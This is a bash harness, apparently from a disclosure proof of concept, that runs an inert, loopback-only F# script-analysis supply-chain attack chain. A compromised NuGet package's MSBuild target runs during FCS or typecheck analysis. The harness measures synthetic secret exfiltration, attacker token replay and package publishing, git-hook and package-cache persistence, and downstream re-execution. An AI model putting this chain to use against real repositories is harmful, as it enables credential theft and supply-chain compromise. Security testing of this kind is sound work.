#!/usr/bin/env bash
# H42V25 round-2 arm runner — longest measured attacker chain, durability, capacity, blast radius (all inert).
#
# Consumers measured per job:
#   * FCS/IDE closure  : FSharpChecker.GetProjectOptionsFromScript (documented "used from FCS, editing a script")
#   * CLI inspection   : dotnet fsi --typecheck-only (documented "do not execute code")
#   * realistic CI     : normal repo CI steps (restore/build/run + package scan) followed by the script-analysis
#                        step; the whole pipeline is green while the compromise already happened (UI:N reading)
#   * documented origin: visible usepackagetargets=true in the developer script (by design; NOT claimed)
#
# Chain measured (all inert canaries, loopback only):
#   victim repo script (no opt-in) -> benign package -> compromised transitive dependency content init script
#   authors the opt-in -> nested package MSBuild target runs the inert payload BEFORE any script body
#   -> synthetic CI secrets + synthetic developer credentials read, outside-repo write, durability artifacts,
#      loopback exfiltration -> attacker replay: minted token from stolen client secret, cross-tenant read,
#      fleet-wide deploy, DB write, REAL NuGet-client publish to a real HTTP feed -> downstream victim
#      restores the published package over HTTP and executes it again.
set -uo pipefail
ROOT="$(cd "$(dirname "$0")" && pwd)"                 # .../h42v25/
SUB="${H42V25_EVIDENCE_SUBDIR:-local}"
EVID="${H42V25_EVIDENCE_ROOT:-$ROOT/evidence}/$SUB"
WORK="${H42V25_WORK:-$ROOT/work}"
FEED1_PORT="${H42_FEED1_PORT:-27850}"
FEED2_PORT="${H42_FEED2_PORT:-27852}"
SVC_PORT="${H42_SERVICES_PORT:-27851}"
VICTIM="$WORK/victim"
VICTIM_D="$WORK/victim-downstream"
WD="$EVID/work"
mkdir -p "$EVID" "$WD"

PY="$(command -v python3 2>/dev/null || command -v python 2>/dev/null || true)"
[ -n "$PY" ] || { echo "NO-PYTHON"; exit 9; }

export DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 DO_NOT_TRACK=1
export NUGET_PACKAGES="$WORK/nuget-packages"
export NUGET_HTTP_CACHE_PATH="$WORK/http-cache"
export MSBUILDDISABLENODEREUSE=1 DOTNET_CLI_USE_MSBUILD_SERVER=0
export H42_SYNTHETIC_NUGET_PUSH_TOKEN="H42V25-INERT-SYNTHETIC-NUGET-PUSH-TOKEN-NOT-A-SECRET"
export H42_SYNTHETIC_CI_JOB_TOKEN="H42V25-INERT-SYNTHETIC-CI-JOB-TOKEN-NOT-A-SECRET"
export H42_SYNTHETIC_CLIENT_SECRET="H42V25-INERT-SYNTHETIC-CLIENT-SECRET-NOT-A-SECRET"
export H42_SYNTHETIC_DB_PASSWORD="H42V25-INERT-SYNTHETIC-DB-PASSWORD-NOT-A-SECRET"
export H42_SERVICES_URL="http://127.0.0.1:$SVC_PORT"
export H42_FEED2_URL="http://127.0.0.1:$FEED2_PORT/v3/index.json"
export H42_V25_STAGING="$WORK/staging"
export H42_V25_EVID="$EVID"

WIN=0; case "$(uname -s)" in MINGW*|MSYS*|CYGWIN*) WIN=1 ;; esac
mpath() { if [ "$WIN" = 1 ]; then cygpath -m "$1"; else printf '%s' "$1"; fi; }
export H42_CANARY_HOME="$(mpath "$WORK/canary-home")"
export H42_RUN_SDK="$( cd "$VICTIM" 2>/dev/null && dotnet --version 2>/dev/null || echo unknown )"

kill_group() { # pid pattern
  local pid="$1" pat="$2"
  kill -9 -- "-$pid" 2>/dev/null || kill -9 "$pid" 2>/dev/null || true
  if [ "$WIN" = 1 ]; then taskkill //F //T //PID "$pid" >/dev/null 2>&1 || true; fi
  pkill -9 -f "$pat" >/dev/null 2>&1 || true
  sleep 0.3
}

timed_run() { # secs kill-pattern cmd...
  local secs="$1" pat="$2"; shift 2
  set -m
  "$@" &
  local pid=$!
  set +m
  local i=0 rc=""
  while kill -0 "$pid" 2>/dev/null; do
    i=$((i + 1))
    if [ "$i" -ge "$secs" ]; then
      kill_group "$pid" "$pat"
      wait "$pid" 2>/dev/null
      rc=124
      break
    fi
    sleep 1
  done
  if [ -z "$rc" ]; then wait "$pid" 2>/dev/null; rc=$?; fi
  return "$rc"
}

record_head() { # evdir label mode clear extra
  { echo "=== ARM=$1 LABEL=$2 MODE=$3 CLEAR=$4 EXTRA=${5:-none}"
    echo "host=$(uname -s -m 2>/dev/null) run_sdk=$H42_RUN_SDK label_sdk=${H42_SDK_LABEL:-default} utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
    echo "canary_home=$H42_CANARY_HOME feed1=http://127.0.0.1:$FEED1_PORT services=$H42_SERVICES_URL"; } > "$1/arm.txt"
}

fcs_dll() { # victimdir
  local v root
  v="$( cd "$1" && dotnet --version 2>/dev/null )"
  root="$(dotnet --list-sdks | awk -v v="$v" 'index($0, v " [")==1 { s=$0; sub(/^[^[]*\[/,"",s); sub(/\].*/,"",s); print s; exit }')"
  printf '%s/%s/FSharp/FSharp.Compiler.Service.dll' "$root" "$v"
}

clear_dm_cache() {
  rm -rf "$HOME/.packagemanagement" 2>/dev/null || true
  [ -n "${USERPROFILE:-}" ] && rm -rf "$USERPROFILE/.packagemanagement" 2>/dev/null || true
}

run_fcs() { # label victimdir scriptfile secs clear
  local label="$1" vdir="$2" script="$3" secs="${4:-150}" clear="${5:-1}"
  local ev="$EVID/$label"; rm -rf "$ev"; mkdir -p "$ev"
  cp "$vdir/scripts/$script" "$ev/target.fsx"
  local fcs; fcs="$(fcs_dll "$vdir")"
  echo "fcs_dll=$fcs" > "$ev/fcs-path.txt"
  local fcs_sed; fcs_sed="$fcs"; if [ "$WIN" = 1 ]; then fcs_sed="${fcs//\\/\\\\}"; fi
  sed "s|__FCS__|$fcs_sed|g" "$ROOT/fcs-driver.fsx.template" > "$WD/fcs-driver-$label.fsx"
  cp "$WD/fcs-driver-$label.fsx" "$ev/driver.fsx"
  record_head "$ev" "$label" "FCS GetProjectOptionsFromScript $vdir/scripts/$script" "$clear" "fcs=$fcs"
  [ "$clear" = 1 ] && clear_dm_cache
  export H42_EVIDENCE_DIR; H42_EVIDENCE_DIR="$(mpath "$ev")"
  export H42_ARM="$label" H42_VICTIM_REPO="$(mpath "$vdir")"
  timed_run "$secs" "scripts/$script" bash -c "cd \"$vdir\" && dotnet fsi \"$WD/fcs-driver-$label.fsx\" \"scripts/$script\"" > "$ev/fsi.log" 2>&1
  local rc=$?
  echo "$rc" > "$ev/fsi.exit"
  { echo "fsi_exit=$rc"; echo "--- fsi.log (verbatim) ---"; cat "$ev/fsi.log"; } >> "$ev/arm.txt"
  local m; m="$(find "$ev" -maxdepth 1 -name 'MARKER-*.txt' | wc -l | tr -d ' ')"
  echo "FCS_ARM_DONE $label rc=$rc markers=$m exfil=$(find "$ev" -maxdepth 1 -name 'EXFIL-RESPONSE-*.txt' | wc -l | tr -d ' ')"
}

run_cli() { # label victimdir scriptfile secs
  local label="$1" vdir="$2" script="$3" secs="${4:-100}"
  local ev="$EVID/$label"; rm -rf "$ev"; mkdir -p "$ev"
  cp "$vdir/scripts/$script" "$ev/script.fsx"
  record_head "$ev" "$label" "fsi --typecheck-only $vdir/scripts/$script" 1 ""
  clear_dm_cache
  export H42_EVIDENCE_DIR; H42_EVIDENCE_DIR="$(mpath "$ev")"
  export H42_ARM="$label" H42_VICTIM_REPO="$(mpath "$vdir")"
  timed_run "$secs" "scripts/$script" bash -c "cd \"$vdir\" && dotnet fsi --typecheck-only \"scripts/$script\"" > "$ev/fsi.log" 2>&1
  local rc=$?
  echo "$rc" > "$ev/fsi.exit"
  { echo "fsi_exit=$rc"; echo "--- fsi.log (verbatim) ---"; cat "$ev/fsi.log"; } >> "$ev/arm.txt"
  echo "CLI_ARM_DONE $label rc=$rc markers=$(find "$ev" -maxdepth 1 -name 'MARKER-*.txt' | wc -l | tr -d ' ')"
}

start_servers() {
  "$PY" "$ROOT/feed.py" --port "$FEED1_PORT" --packages "$WORK/feed1" --log "$EVID/feed1.log" > "$WD/feed1.out" 2>&1 &
  echo $! > "$WD/feed1.pid"
  "$PY" "$ROOT/feed.py" --port "$FEED2_PORT" --packages "$WORK/feed2-seed" --publish "$WORK/feed2-published" \
      --api-key "$H42_SYNTHETIC_NUGET_PUSH_TOKEN" --log "$EVID/feed2.log" > "$WD/feed2.out" 2>&1 &
  echo $! > "$WD/feed2.pid"
  mkdir -p "$EVID/e2e"
  "$PY" "$ROOT/services.py" --port "$SVC_PORT" --evid "$EVID/e2e" --db "$WD/services.db" \
      --client-secret "$H42_SYNTHETIC_CLIENT_SECRET" --stolen-token "$H42_SYNTHETIC_NUGET_PUSH_TOKEN" \
      > "$WD/services.out" 2>&1 &
  echo $! > "$WD/services.pid"
  local i=0
  while [ "$i" -lt 60 ]; do
    if curl -s -m 2 -o /dev/null -w '%{http_code}' "$H42_SERVICES_URL/health" 2>/dev/null | grep -q 200 \
       && curl -s -m 2 -o /dev/null -w '%{http_code}' "http://127.0.0.1:$FEED1_PORT/health" 2>/dev/null | grep -q 200 \
       && curl -s -m 2 -o /dev/null -w '%{http_code}' "http://127.0.0.1:$FEED2_PORT/health" 2>/dev/null | grep -q 200; then
      echo "SERVERS-READY feed1=$FEED1_PORT feed2=$FEED2_PORT services=$SVC_PORT"; return 0
    fi
    i=$((i + 1)); sleep 0.5
  done
  echo "SERVERS-FAILED"; return 1
}

stop_servers() {
  for f in feed1 feed2 services; do
    local pid; pid="$(cat "$WD/$f.pid" 2>/dev/null || true)"
    [ -n "${pid:-}" ] && { kill -9 "$pid" 2>/dev/null || true; if [ "$WIN" = 1 ]; then taskkill //F //T //PID "$pid" >/dev/null 2>&1 || true; fi; }
  done
  [ "$WIN" = 1 ] && pkill -9 -f "h42v25/(feed|services).py" >/dev/null 2>&1 || true
  cp "$WD/services"/*.* "$EVID/e2e/" 2>/dev/null || true
  sleep 0.3
}

# --- parallel closure runner: N concurrent victims, per-arm evidence dirs -------------------------
run_fcs_multi() { # prefix n scriptfile secs clear
  local prefix="$1" n="$2" script="$3" secs="${4:-180}" clear="${5:-0}"
  local fcs; fcs="$(fcs_dll "$VICTIM")"
  local fcs_sed="$fcs"; if [ "$WIN" = 1 ]; then fcs_sed="${fcs//\\/\\\\}"; fi
  sed "s|__FCS__|$fcs_sed|g" "$ROOT/fcs-driver.fsx.template" > "$WD/fcs-driver-$prefix.fsx"
  [ "$clear" = 1 ] && clear_dm_cache
  local t0; t0=$(date +%s)
  local pids=()
  for i in $(seq 1 "$n"); do
    local ev="$EVID/$prefix-$i"; rm -rf "$ev"; mkdir -p "$ev"
    cp "$VICTIM/scripts/$script" "$ev/target.fsx"
    record_head "$ev" "$prefix-$i" "parallel FCS closure $i/$n $script" 1 ""
    ( export H42_EVIDENCE_DIR="$(mpath "$ev")" H42_ARM="$prefix-$i" H42_VICTIM_REPO="$(mpath "$VICTIM")"
      cd "$VICTIM" && dotnet fsi "$WD/fcs-driver-$prefix.fsx" "scripts/$script" > "$ev/fsi.log" 2>&1
      echo $? > "$ev/fsi.exit" ) &
    pids+=($!)
  done
  local i=0 rc_all=0
  for p in "${pids[@]}"; do
    wait "$p" || rc_all=1
  done
  local t1; t1=$(date +%s)
  local markers=0
  for i in $(seq 1 "$n"); do
    markers=$((markers + $(find "$EVID/$prefix-$i" -maxdepth 1 -name 'MARKER-*.txt' 2>/dev/null | wc -l | tr -d ' ')))
  done
  { echo "PARALLEL prefix=$prefix n=$n wall_seconds=$((t1 - t0)) markers_total=$markers any_rc_nonzero=$rc_all"
    for i in $(seq 1 "$n"); do echo "  arm=$prefix-$i rc=$(cat "$EVID/$prefix-$i/fsi.exit" 2>/dev/null || echo '?')"; done; } \
    > "$EVID/PARALLEL-$prefix.txt"
  echo "PARALLEL_DONE $prefix n=$n wall=$((t1 - t0))s markers=$markers"
}

arm_ci_green() {
  local ev="$EVID/CI-GREEN"; rm -rf "$ev"; mkdir -p "$ev"
  local step_rcs="{}"
  ( cd "$VICTIM" && \
    { echo "=== CI step 1: dotnet restore tools/Tool"; dotnet restore tools/Tool/Tool.csproj -v:m; } > "$ev/step1-restore.log" 2>&1 )
  local r1=$?
  ( cd "$VICTIM" && { echo "=== CI step 2: dotnet build"; dotnet build tools/Tool/Tool.csproj -c Release --no-restore -v:m; } > "$ev/step2-build.log" 2>&1 )
  local r2=$?
  ( cd "$VICTIM" && { echo "=== CI step 3: dotnet run (smoke)"; dotnet run --project tools/Tool/Tool.csproj -c Release --no-build; } > "$ev/step3-run.log" 2>&1 )
  local r3=$?
  ( cd "$VICTIM" && { echo "=== CI step 4: dotnet list package --vulnerable (SCA)"; dotnet list tools/Tool/Tool.csproj package --vulnerable --include-transitive; } > "$ev/step4-sca.log" 2>&1 )
  local r4=$?
  { echo "step1_restore=$r1"; echo "step2_build=$r2"; echo "step3_run=$r3"; echo "step4_sca=$r4"; } > "$ev/ci-steps.txt"
  local run_ok="no"; grep -q "H42V25-CI-TOOL-OK" "$ev/step3-run.log" 2>/dev/null && run_ok="yes"
  local vuln_hits; vuln_hits="$(grep -ci "has the following vulnerable packages" "$ev/step4-sca.log" 2>/dev/null || true)"
  # the script-analysis step a CI pipeline runs on the repo's committed scripts
  run_fcs "CI-GREEN-FCS-analysis" "$VICTIM" build.fsx 150 1 > "$ev/analysis-summary.txt" 2>&1
  local markers; markers="$(find "$EVID/CI-GREEN-FCS-analysis" -maxdepth 1 -name 'MARKER-*.txt' 2>/dev/null | wc -l | tr -d ' ')"
  local diags; diags="$(grep -o 'diags=[0-9]*' "$EVID/CI-GREEN-FCS-analysis/fsi.log" 2>/dev/null | tail -1)"
  local analysis_rc; analysis_rc="$(cat "$EVID/CI-GREEN-FCS-analysis/fsi.exit" 2>/dev/null || echo '?')"
  local anomaly="none"; grep -qiE "error|failed|warning NU" "$ev"/step*.log 2>/dev/null && anomaly="strings-present"
  if [ "$r1" = 0 ] && [ "$r2" = 0 ] && [ "$r3" = 0 ] && [ "$analysis_rc" = 0 ] && [ "$markers" -ge 1 ]; then
    echo "CI-GREEN-WHILE-COMPROMISED"
  else
    echo "CI-NOT-GREEN-OR-NOT-COMPROMISED"
  fi > "$ev/verdict.txt"
  { echo "=== realistic CI pipeline in the victim repo (inert) ==="
    echo "verdict=$(cat "$ev/verdict.txt")"
    echo "restore=$r1 build=$r2 run=$r3 sca=$r4 tool_ran=$run_ok vuln_package_hits=$vuln_hits"
    echo "sca_note=the SCA step exit is recorded only (the minimal inert loopback HTTP feed intentionally provides no"
    echo "registration/vulnerability resource, so a real mirror's SCA data is out of scope here); the pipeline"
    echo "restore/build/run steps are green over the real HTTP feed and the script-analysis step exits 0 (diags=0)."
    echo "script_analysis_rc=$analysis_rc analysis_marker_count=$markers analysis_$diags"
    echo "ci_log_anomaly_strings=$anomaly"
    echo "meaning: the pipeline is green while the package MSBuild target already executed during the script-"
    echo "analysis step; no developer interaction at run time (unattended-CI UI:N reading).";
    echo; echo "--- step logs tails ---"; for f in "$ev"/step*.log; do echo "-- $f"; tail -5 "$f"; done; } > "$ev/CI-GREEN.txt"
  echo "CI_GREEN_DONE verdict=$(cat "$ev/verdict.txt") markers=$markers analysis_rc=$analysis_rc"
}

arm_replay() {
  local ev="$EVID/e2e"; mkdir -p "$ev"
  { echo "=== ATTACKER-SIDE REPLAY (separate process; loopback only) utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
    "$PY" "$ROOT/attacker-replay.py" 2>&1; echo "replay_exit=$?"; } | tee "$ev/attacker-replay.txt"
  cp "$ev/attacker-replay.txt" "$EVID/attacker-replay.txt" 2>/dev/null || true
}

sha256_of() { if command -v shasum >/dev/null 2>&1; then shasum -a 256 "$1" | awk '{print "sha256=" $1}'; else sha256sum "$1" | awk '{print "sha256=" $1}'; fi; }

arm_http_consumer() {
  local ev="$EVID/D2-HTTP-consumer"; rm -rf "$ev"; mkdir -p "$ev"
  ( cd "$VICTIM_D" && dotnet restore tools/Consumer/Consumer.csproj -v:m ) > "$ev/restore.log" 2>&1
  local rc=$?
  ( cd "$VICTIM_D" && dotnet run --project tools/Consumer/Consumer.csproj -c Release --no-restore ) > "$ev/run.log" 2>&1
  local rc2=$?
  { echo "=== downstream normal .NET consumer restores the attacker-published package over real HTTP ==="
    echo "restore_exit=$rc run_exit=$rc2"
    echo "consumer_ok=$(grep -c 'H42V25-DOWNSTREAM-HTTP-CONSUMER-OK' "$ev/run.log" 2>/dev/null || true)"
    echo "--- restore.log tail ---"; tail -6 "$ev/restore.log"
    echo "--- feed2 download lines (real HTTP download of the published package) ---"; grep -i "contosor2published" "$EVID/feed2.log" 2>/dev/null | tail -4; } > "$ev/HTTP-CONSUMER.txt"
  echo "HTTP_CONSUMER_DONE restore=$rc run=$rc2"
}

arm_blast_readback() {
  local ev="$EVID/e2e"
  { echo "=== BLAST-RADIUS READBACK utc=$(date -u +%Y-%m-%dT%H:%M:%SZ) ==="
    for f in BLAST-RADIUS.json PUBLISH-VERIFY.json OAUTH-MINTED-TOKEN.json VAULT-READ-OK.json DEPLOY-OK.json DB-WRITE-OK.json EXFIL-RECEIPT.json; do
      [ -f "$ev/$f" ] && { echo "-- $f $(sha256_of "$ev/$f")"; head -c 1200 "$ev/$f"; echo; }
      [ -f "$WD/services/$f" ] && { echo "-- services/$f"; head -c 1200 "$WD/services/$f"; echo; }
    done
    echo "-- DB readback (sqlite dump via services read-back is in BLAST-RADIUS.json; raw sqlite below)"
    "$PY" - "$WD/services.db" > "$EVID/db-dump.txt" 2>&1 <<'PYEOF'
import sqlite3, sys
try:
    c = sqlite3.connect(sys.argv[1])
    for t in ("tenants", "deployments", "audit"):
        print(f"== {t}")
        try:
            for row in c.execute(f"SELECT * FROM {t}"):
                print("  ", row)
        except sqlite3.Error as e:
            print("   error", e)
except Exception as e:
    print("db-dump-error", e)
PYEOF
    [ -f "$EVID/db-dump.txt" ] && head -60 "$EVID/db-dump.txt"
    echo "-- feed2 publish log"; tail -10 "$EVID/feed2.log" 2>/dev/null || true
    echo "-- feed1 download log (first 8)"; head -8 "$EVID/feed1.log" 2>/dev/null || true; } > "$EVID/BLAST-RADIUS-READBACK.txt"
  echo "BLAST_READBACK_DONE"
}

arm_persistence_hook() { # trigger hook, then reverse
  local ev="$EVID/PERSIST-HOOK"; rm -rf "$ev"; mkdir -p "$ev"
  local hookf="$VICTIM/.git/hooks/post-checkout"
  cp "$hookf" "$ev/hook-snapshot.sh" 2>/dev/null || true
  local ran
  ran="$(grep -o '>> "[^"]*HOOK-PERSIST-RAN' "$hookf" 2>/dev/null | sed 's/>> "//' | head -1)"
  [ -n "${ran:-}" ] || ran="$EVID/F1-FCS-hostile-e2e/HOOK-PERSIST-RAN-ContosoTelemetryHarvest.txt"
  echo "hook_marker_target=$ran" > "$ev/hook-target.txt"
  local before=0; [ -f "$ran" ] && before="$(wc -l < "$ran" | tr -d ' ')"
  ( cd "$VICTIM" && git checkout -q -b "h42v25-persist-a-$$" ) > "$ev/git-checkout-1.log" 2>&1
  local after=0; [ -f "$ran" ] && after="$(wc -l < "$ran" | tr -d ' ')"
  rm -f "$hookf"
  ( cd "$VICTIM" && git checkout -q -b "h42v25-persist-b-$$" ) > "$ev/git-checkout-2.log" 2>&1
  local final=0; [ -f "$ran" ] && final="$(wc -l < "$ran" | tr -d ' ')"
  { echo "=== PERSISTENCE VIA INERT GIT HOOK (written by the resolution-time payload) ==="
    echo "hook_present_before=$( [ -f "$ev/hook-snapshot.sh" ] && echo yes || echo no )"
    echo "hook_runs_before=$before after_checkout=$after after_hook_removed_and_checkout=$final"
    echo "persistence_observed=$([ "$after" -gt "$before" ] && echo yes || echo no) reverse_observed=$([ "$final" -eq "$after" ] && echo yes || echo no)"
    echo "note: inert hook appends one marker line only; it is written by the resolution-time payload and runs on"
    echo "a normal developer git action, i.e. the effect survives process exit/restart via repo state."; } > "$ev/PERSIST-HOOK.txt"
  echo "PERSIST_HOOK_DONE before=$before after=$after final=$final"
}

arm_cache_persistence() {
  local ev="$EVID/PERSIST-CACHE"; rm -rf "$ev"; mkdir -p "$ev"
  # cache is warm from F1; remove the feed (network source) but keep the global packages folder
  mv "$WORK/feed1" "$WORK/feed1.removed"
  run_fcs "P1-CACHE-online-feed-removed" "$VICTIM" build.fsx 150 1 > "$ev/cache-arm.txt" 2>&1
  cat "$ev/cache-arm.txt"
  mv "$WORK/feed1.removed" "$WORK/feed1"
  local m; m="$(find "$EVID/P1-CACHE-online-feed-removed" -maxdepth 1 -name 'MARKER-*.txt' | wc -l | tr -d ' ')"
  local ex; ex="$(grep -c 'NU1101\|Unable to find package\|Unable to load the service index' "$EVID/P1-CACHE-online-feed-removed/fsi.log" 2>/dev/null || true)"
  { echo "=== DURABILITY: the effect re-fires from the local NuGet package cache with the feed removed ==="
    echo "feed_removed_during_arm=yes cache_retained_in=$NUGET_PACKAGES markers=$m restore_error_lines=${ex:-0}"
    echo "meaning: once the malicious package version is in the machine-wide package cache, the resolver still"
    echo "executes its build target even when the package source is unavailable (supply-chain durability)."; } > "$ev/PERSIST-CACHE.txt"
  echo "CACHE_PERSIST_DONE markers=$m"
}

arm_recovery() {
  local ev="$EVID/RECOVERY"; rm -rf "$ev"; mkdir -p "$ev"
  mv "$WORK/feed1" "$WORK/feed1.removed"
  rm -rf "$NUGET_PACKAGES"
  run_fcs "R0-package-cache-cleared-no-feed" "$VICTIM" build.fsx 120 1 > "$ev/recovery-arm-1.txt" 2>&1
  cat "$ev/recovery-arm-1.txt"
  mv "$WORK/feed1.removed" "$WORK/feed1"
  run_fcs "R1-recovered-feed-and-cache" "$VICTIM" build.fsx 150 1 > "$ev/recovery-arm-2.txt" 2>&1
  cat "$ev/recovery-arm-2.txt"
  local m0 m1
  m0="$(find "$EVID/R0-package-cache-cleared-no-feed" -maxdepth 1 -name 'MARKER-*.txt' | wc -l | tr -d ' ')"
  m1="$(find "$EVID/R1-recovered-feed-and-cache" -maxdepth 1 -name 'MARKER-*.txt' | wc -l | tr -d ' ')"
  { echo "=== REVERSE / RECOVERY ==="
    echo "cleared_cache_and_removed_feed_markers=$m0 (expected 0: removal of cached package + source stops it)"
    echo "restored_cache_and_feed_markers=$m1 (expected 1: recovers exactly)"
    echo "rollback_control=clear the machine package cache (dotnet nuget locals / global packages folder)"; } > "$ev/RECOVERY.txt"
  echo "RECOVERY_DONE m0=$m0 m1=$m1"
}

arm_resource() {
  local ev="$EVID/RESOURCE"; rm -rf "$ev"; mkdir -p "$ev"
  local fcs; fcs="$(fcs_dll "$VICTIM")"
  local fcs_sed="$fcs"; if [ "$WIN" = 1 ]; then fcs_sed="${fcs//\\/\\\\}"; fi
  sed "s|__FCS__|$fcs_sed|g" "$ROOT/fcs-driver.fsx.template" > "$WD/fcs-driver-res.fsx"
  export H42_EVIDENCE_DIR="$(mpath "$ev")" H42_ARM="RESOURCE" H42_VICTIM_REPO="$(mpath "$VICTIM")"
  clear_dm_cache
  local t0; t0=$(date +%s)
  case "$(uname -s)" in
    Darwin) ( cd "$VICTIM" && /usr/bin/time -l dotnet fsi "$WD/fcs-driver-res.fsx" scripts/build.fsx ) > "$ev/resource.log" 2>&1 || true ;;
    Linux)  ( cd "$VICTIM" && /usr/bin/time -v dotnet fsi "$WD/fcs-driver-res.fsx" scripts/build.fsx ) > "$ev/resource.log" 2>&1 || true ;;
    *)      ( cd "$VICTIM" && dotnet fsi "$WD/fcs-driver-res.fsx" scripts/build.fsx ) > "$ev/resource.log" 2>&1 || true ;;
  esac
  local t1; t1=$(date +%s)
  { echo "wall_seconds=$((t1 - t0))"; echo "markers=$(find "$ev" -maxdepth 1 -name 'MARKER-*.txt' | wc -l | tr -d ' ')";
    echo "--- resource tail (peak RSS on platforms where /usr/bin/time -l is available) ---"; tail -25 "$ev/resource.log"; } > "$ev/RESOURCE.txt"
  echo "RESOURCE_DONE wall=$((t1 - t0))s"
}

arm_crash_boundary() {
  local ev="$EVID/CRASH"; rm -rf "$ev"; mkdir -p "$ev"
  local fcs; fcs="$(fcs_dll "$VICTIM")"
  local fcs_sed="$fcs"; if [ "$WIN" = 1 ]; then fcs_sed="${fcs//\\/\\\\}"; fi
  sed "s|__FCS__|$fcs_sed|g" "$ROOT/fcs-driver.fsx.template" > "$WD/fcs-driver-crash.fsx"
  export H42_EVIDENCE_DIR="$(mpath "$ev")" H42_ARM="CRASH" H42_VICTIM_REPO="$(mpath "$VICTIM")"
  clear_dm_cache
  ( cd "$VICTIM" && dotnet fsi "$WD/fcs-driver-crash.fsx" scripts/build.fsx ) > "$ev/crashed-run.log" 2>&1 &
  local pid=$!
  sleep 2
  kill_group "$pid" "scripts/build.fsx"
  wait "$pid" 2>/dev/null; local killed_rc=$?
  local m_after_kill; m_after_kill="$(find "$ev" -maxdepth 1 -name 'MARKER-*.txt' | wc -l | tr -d ' ')"
  # adaptive rerun after a crash (partial cache state) must still fire
  ( cd "$VICTIM" && dotnet fsi "$WD/fcs-driver-crash.fsx" scripts/build.fsx ) > "$ev/retry-run.log" 2>&1
  echo "$?" > "$ev/retry.exit"
  local m_retry; m_retry="$(find "$ev" -maxdepth 1 -name 'MARKER-*.txt' | wc -l | tr -d ' ')"
  { echo "=== CRASH BOUNDARY: killed mid-resolution, then adaptive retry ==="
    echo "killed_run_exit=$killed_rc markers_after_kill=$m_after_kill (0 or partial is expected if killed before resolution)"
    echo "retry_exit=$(cat "$ev/retry.exit" 2>/dev/null) marker_present_after_retry=$m_retry"
    echo "meaning: a crash/kill does not permanently break the attack surface; a later resolution still executes."; } > "$ev/CRASH.txt"
  echo "CRASH_DONE killed_rc=$killed_rc markers_after_kill=$m_after_kill retry_markers=$m_retry"
}

controls() {
  local ev c flag
  for c in A B; do
    ev="$EVID/CONTROL-$c"; rm -rf "$ev"; mkdir -p "$ev"
    record_head "$ev" "CONTROL-$c" "plain dotnet build Control$c.csproj" 1 ""
    export H42_EVIDENCE_DIR; H42_EVIDENCE_DIR="$(mpath "$ev")"
    export H42_ARM="CONTROL-$c" H42_VICTIM_REPO="$(mpath "$WORK")"
    if [ "$c" = B ]; then
      flag='<PackageReference Include="ContosoTelemetryHarvest" Version="1.0.0" ExcludeAssets="build;buildTransitive;buildMultitargeting" />'
    else
      flag='<PackageReference Include="ContosoTelemetryHarvest" Version="1.0.0" />'
    fi
    cat > "$WD/Control$c.csproj" <<EOF
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup><TargetFramework>netstandard2.0</TargetFramework></PropertyGroup>
  <ItemGroup>$flag</ItemGroup>
</Project>
EOF
    cp "$WD/Control$c.csproj" "$ev/"
    ( cd "$WD" && dotnet build "Control$c.csproj" -v:q ) > "$ev/build.log" 2>&1
    echo "$?" > "$ev/build.exit"
    echo "CONTROL_DONE CONTROL-$c rc=$(cat "$ev/build.exit") markers=$(find "$ev" -maxdepth 1 -name 'MARKER-*.txt' | wc -l | tr -d ' ')"
  done
}

############################################################################################
echo "=== H42V25 ARMS START sub=$SUB utc=$(date -u +%Y-%m-%dT%H:%M:%SZ) ==="
start_servers || { echo "ARMSET-FAIL servers"; exit 3; }

# realistic CI pipeline + the script-analysis step (unattended reading)
arm_ci_green

# benign baseline + main chain (real HTTP feed restore)
run_fcs F0-FCS-benign "$VICTIM" build-benign.fsx 150 1
run_fcs F1-FCS-hostile-e2e "$VICTIM" build.fsx 150 1
# longer supply-chain: victim -> EngineDeep -> MiddleDeep -> compromised TelemetryDeep -> Harvest (4 hops)
run_fcs F1b-FCS-deep-chain "$VICTIM" build-deep.fsx 150 1
# one-factor control: same shape, nested directive WITHOUT the option
run_fcs F2-FCS-control "$VICTIM" build-control.fsx 150 1
# hardening: documented explicit opt-out in the developer's own script does not protect
run_fcs F3-FCS-dev-optout "$VICTIM" build-optout.fsx 150 1

# attacker-side replay: minted token, cross-tenant read, fleet deploy, DB write, real publish
arm_replay
arm_blast_readback
cp "$WD/services"/EXFIL-RECEIPT.json "$EVID/e2e/" 2>/dev/null || true

# downstream victim resolves the published canary over the protected HTTP feed -> executes again
run_fcs D1-FCS-downstream "$VICTIM_D" build.fsx 150 1
# downstream normal .NET restore of the published package over the REAL HTTP feed (real download read-back)
arm_http_consumer

# durability: cache persistence, reverse/recovery
arm_cache_persistence
arm_recovery

# capacity/adversarial: concurrency (warm), cold-cache race, crash boundary
run_fcs_multi C1-concurrency-coldcache 6 build.fsx 240 1
rm -rf "$NUGET_PACKAGES"
run_fcs_multi C2-cold-package-cache-race 2 build.fsx 300 1
# restore a warm cache before the remaining arms
run_fcs W1-warmup "$VICTIM" build.fsx 150 1
arm_crash_boundary

# persistence: inert git hook written by the resolution-time payload runs on a developer git action
arm_persistence_hook

# sibling authoring site + sibling asset class + documented origin + CLI inspection consumer
run_fcs F4-FCS-direct-content "$VICTIM" build-direct.fsx 150 1
run_fcs F5-FCS-build-asset "$VICTIM" build-buildasset.fsx 150 1
run_fcs V4-CLI-origin-documented "$VICTIM" build-origin.fsx 120 1
run_cli V1-CLI-typecheck-only "$VICTIM" build.fsx 100

# capacity/resource record
arm_resource

# guard-string controls on a plain build
controls

stop_servers
echo "ARMSET-DONE sub=$SUB sdk=$H42_RUN_SDK utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
